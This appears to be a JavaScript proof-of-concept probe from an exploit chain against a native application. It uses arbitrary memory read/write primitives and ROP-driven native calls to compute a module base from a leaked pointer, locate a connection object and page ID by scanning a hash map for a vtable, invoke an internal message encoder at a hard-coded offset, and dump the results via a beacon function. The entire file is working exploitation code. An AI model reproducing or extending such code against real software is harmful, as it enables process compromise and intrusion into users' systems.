// probe465 — build the 0x9a1 encoder and dump its wire buffer (no send).
// P464: 0x70b190(S, conn, 0x9a1, pageID, S+8) builds the message; enc=*(u64*)S.
// The send 0x70b210 only queues and self-deadlocks/faults from our ROP thread.
// This probe builds the encoder and ARW-dumps enc/S so we can see the framing.
// Rounds: 0 no-op | 1 build encoder | 2 summary
let base = 0n, conn = 0n, pageID = 0n, S = 0, ok = 0;
let enc = 0n, dumpS = '', dumpE = '';
function recon() {
  try {
    const t = native_context.targets;
    base = BigInt.asUintN(64, BigInt(t.ap)) - 0x3145ab0n;
    const wp = BigInt.asUintN(64, read64(Number(base + 0x336e268n)));
    conn = BigInt.asUintN(64, read64(Number(wp + 0x20n)));
    const map = BigInt.asUintN(64, read64(Number(wp + 0x78n)));
    let mask = 0;
    try { mask = Number(BigInt.asUintN(32, read64(Number(map - 8n)))) & 0xffff; } catch (e) {}
    const vt = base + 0x31bc320n;
    for (let i = 0; i <= mask && i < 0x400; i++) {
      try {
        const key = BigInt.asUintN(64, read64(Number(map + BigInt(i * 16))));
        if (key === 0n || key === 0xffffffffffffffffn) continue;
        const val = BigInt.asUintN(64, read64(Number(map + BigInt(i * 16 + 8))));
        if (val < 0x1000n) continue;
        if (BigInt.asUintN(64, read64(Number(val))) === vt) { pageID = key; break; }
      } catch (e) {}
    }
    ok = pageID !== 0n && conn > 0x1000n ? 1 : 0;
    beacon('P465R', `base=0x${base.toString(16)}|conn=0x${conn.toString(16)}|pageID=0x${pageID.toString(16)}|ok=${ok}`);
  } catch (e) { ok = 0; beacon('P465R', `err=${String(e)}`); }
}
function poc_prepare() {
  globalThis.POC_ROUNDS = 3;
  globalThis.PROBE_OUTPUTS = [];
  recon();
  S = malloc(0x240);
  for (let i = 0; i < 0x240; i++) write8(S + i, 0);
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 1 && ok) {
    const encAddr = Number(base) + 0x70b190;
    return [
      { address: encAddr, args: [S, Number(conn), 0x9a1, Number(pageID), S + 8, 0], tag: 'enc' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const R = globalThis.POC_ROUND;
  if (R === 1 && ok) {
    try {
      enc = BigInt.asUintN(64, read64(S));
      dumpS = hex_bytes(read_memory(S, 0x20, 'S'));
      if (enc > 0x1000n) dumpE = hex_bytes(read_memory(Number(enc), 0x60, 'E'));
      beacon('P465E', `S=0x${S.toString(16)}|enc=0x${enc.toString(16)}|dumpS=${dumpS}|dumpE=${dumpE}`);
    } catch (e) { beacon('P465E', `err=${String(e)}`); }
  }
  if (R === 2) beacon('P465', `ok=${ok}|pageID=0x${pageID.toString(16)}|enc=0x${enc.toString(16)}`);
  return false;
}
function poc_finish() {}
